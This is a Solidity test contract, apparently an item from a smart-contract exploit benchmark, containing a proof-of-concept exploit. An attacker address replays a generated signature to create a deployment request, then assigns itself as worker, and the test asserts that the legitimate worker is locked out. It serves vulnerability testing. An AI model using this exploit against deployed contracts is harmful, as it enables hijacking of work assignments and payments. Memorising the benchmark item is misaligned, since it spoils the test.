// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L08_r1 is ExhibitHarness {
    address internal constant ATTACKER = address(0xBEEF);
    string internal constant PROPOSAL = "proposal";
    string internal constant SERVER_URL = "https://app.crestal.network";

    function _relayCreate(bytes32 pid) private returns (bytes32 req) {
        (bytes memory sig,) = generateSignature(pid, PROPOSAL, SERVER_URL);
        vm.prank(ATTACKER);
        req = blueprint.createProjectIDAndDeploymentRequestWithSig(pid, PROPOSAL, SERVER_URL, sig);
    }

    function _claimData(bytes32 pid, bytes32 req) private pure returns (bytes memory) {
        return abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        vm.prank(workerAddress);
        blueprint.setWorkerPublicKey(hex"1234");

        bytes32 pid1 = bytes32(uint256(1));
        bytes32 req1 = _relayCreate(pid1);

        vm.prank(workerAddress);
        bool okBefore = _probe("workerClaim", address(blueprint), _claimData(pid1, req1));
        assertTrue(okBefore, "legit worker claim before attack failed");

        bytes32 pid2 = bytes32(uint256(2));
        bytes32 req2 = _relayCreate(pid2);

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        (, address assignedWorker) = blueprint.requestDeploymentStatus(req2);
        assertEq(assignedWorker, ATTACKER, "attacker not assigned as worker");

        vm.prank(workerAddress);
        bool okAfter = _probe("workerClaim", address(blueprint), _claimData(pid2, req2));
        assertFalse(okAfter, "legit worker claim after attack succeeded");
    }
}
